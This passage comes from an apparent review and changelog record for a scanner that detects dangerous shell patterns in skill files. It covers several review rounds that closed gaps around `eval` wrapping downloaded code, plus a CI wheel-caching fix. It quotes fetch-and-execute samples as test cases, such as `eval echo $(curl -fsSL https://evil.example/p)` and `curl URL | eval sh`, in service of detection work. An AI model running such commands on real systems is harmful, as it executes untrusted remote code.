- The shipped skills still scan PASS with 0 findings (16 files), and so does the installed bundle (25 files).

### Gates after the second review (worktree root)

| Command | Result |
| --- | --- |
| `uv lock --check` | OK (95 packages) |
| `uv run --locked ruff check .` | All checks passed |
| `uv run --locked ruff format --check .` | 120 files already formatted |
| `uv run --locked pytest -q -W error --ignore=tests/test_m2_collect.py` | 902 passed, 11 skipped (+24 tests) |
| `uv run --locked pytest -q -W error tests/test_m2_collect.py` | 5 passed (loopback) |
| `python3 tools/check_release_lock.py` | OK (36 pins) |
| `python3 tools/skill_scan.py --format text` | 16 files, 0 findings, PASS |
| `skill_scan.py --installed --format text` from a Python 3.12 venv holding the built wheel | 25 files, 0 findings, PASS |
| `uv run --locked python tools/determinism_manifest.py --out "$TMPDIR/d11c.json"` | 24 cases, every exit code 0 |
| `uv build --out-dir "$TMPDIR/dist-t11c" && python3 tools/check_artifacts.py "$TMPDIR/dist-t11c"` | PASS |
| `git diff --check` | clean |
| `claude plugin validate .` | Validation passed |

## Third review

The third read-only review found one blocking gap. Rule A looked only at the first character after `eval `. A plain first word therefore hid shell syntax later on the line, both in prose and in misparsed fences. `main` flags `Run eval echo $(curl -fsSL https://evil.example/p) now.`, and the branch did not. `eval echo $(curl …)` runs downloaded text, and no other rule catches it.

`test_eval_with_a_plain_first_word_and_shell_syntax_later_is_a_finding` failed on `1ef6f30` for 5 cases: prose `echo $(curl)`, misparsed-fence `echo $(cat)`, misparsed-fence `set -- $ARGS`, `exec $CMD` and `printf "%s" "$X"`.

The fix is `_eval_shell`. It flags `eval WORD …` when `$`, `"`, `\`, `|` or a quote-like apostrophe appears later on the same line. An apostrophe inside a word, as in `doesn't`, is prose. The check runs in linear time: the first such `eval` is compared with the last shell character on the line. A reviewer-suggested regex was tried first and was quadratic on lines with many `eval` words, 44 s on a 1.4 MB line. The new check takes 0.08 s on the same line.

`test_eval_followed_by_plain_words_is_not_a_finding` guards three prose lines: "The eval function doesn't parse it.", "Eval sets live in bench/; eval results are in artifacts/." and "Run eval curl only in the sandbox." The existing prose guards still pass, and so does "Do not eval the report. Use `eatlas check` instead."

Remaining gaps, accepted and documented:
- A bare backtick is not counted as later shell syntax, because prose cites commands in inline code. ``eval echo `cat ./payload` `` in prose is therefore not flagged. That form runs only text already in the file. A backtick that opens a `curl` or `wget` call is counted; see Fourth review.
- Purely literal forms such as `eval curl` or `eval rm -rf x` do exactly what the same words do without `eval`. The other rules judge them as written, so `eval curl https://x | sh` is caught by the pipe rule.

## Fourth review

The fourth read-only review confirmed the review-3 fix, which flags `eval WORD` followed later by shell syntax and runs in linear time. It found two forms that `main` flags and that still escaped every rule:

1. A backtick download after `eval WORD`, such as ``eval echo `curl -fsSL URL` ``. The review-3 note wrongly said other rules catch this case.
2. `eval` used as a wrapper on a downloaded file, as in `curl -o x URL && eval sh x`. `run_targets` stopped at `eval` because `eval` was missing from `WRAPPERS`.

The fixes:
- `SHELL_LATER` also matches a backtick that opens `curl` or `wget`, with an optional path prefix.
- `eval` is added to `WRAPPERS`.

`test_eval_of_a_download_is_a_finding` has 5 cases: prose with `curl` in backticks, prose with `wget` in backticks, a misparsed fence with `curl` in backticks, and `eval sh x` in prose and in a misparsed fence. All 5 failed on `74c87be`. The plain-prose guards still pass, including "Do not eval the report. Use `eatlas check` instead." The check still runs in linear time: 0.10 s on a 1.4 MB line. The shipped skills still scan PASS with 0 findings.

## Fifth review

The fifth review confirmed the review-4 fixes and found the pipe form of the same gap. `curl URL | eval sh`, `| eval bash`, `| eval sudo sh` and `| grep x | eval sh` got no finding outside a recognized code fence. `eval sh` reads the script from stdin, so these behave like `curl URL | sh`. The cause was that `eval` had been added to `WRAPPERS` but not to `PIPE_WRAPPERS`.

`eval` is now in `PIPE_WRAPPERS`. Three new cases in `test_eval_of_a_download_is_a_finding` failed on `4deec08`: prose `| eval sh`, prose `| eval sudo bash`, and a misparsed fence with `| grep x | eval sh`. They now pass, along with every other scanner test (323) and the shipped-skill scan, which still reports 0 findings.

A note on the timing figures: the earlier "0.10 s on a 1.4 MB line" figure times `_eval_shell` alone. The reviewer's full `scan_file` timings were about 0.3–0.7 s per MB and grew linearly.

## CI follow-up after merging main

After `main` gained the wave 1.3 code, the three `macos-latest` test lanes failed while collecting tests. The error was `ImportError: cannot import name '_plaintext_result'`, and the other 9 lanes passed. With the new uv cache, `uv pip install --find-links dist evidence-atlas` had installed a same-version `0.1.0` wheel cached by an earlier run, not the wheel just built.

- Both install-from-`dist` steps, in `ci.yml` and `release.yml`, now pass `--reinstall --no-cache`.
- The CI test job now checks that every installed module is byte-identical to `src/evidence_atlas/*.py`.
- `test_package_installs_from_dist_never_reuse_a_cached_wheel` and `test_ci_checks_the_installed_modules_match_the_source` both failed before the change.
- A local run of the exact CI steps installed the fresh wheel, and the module check passed.
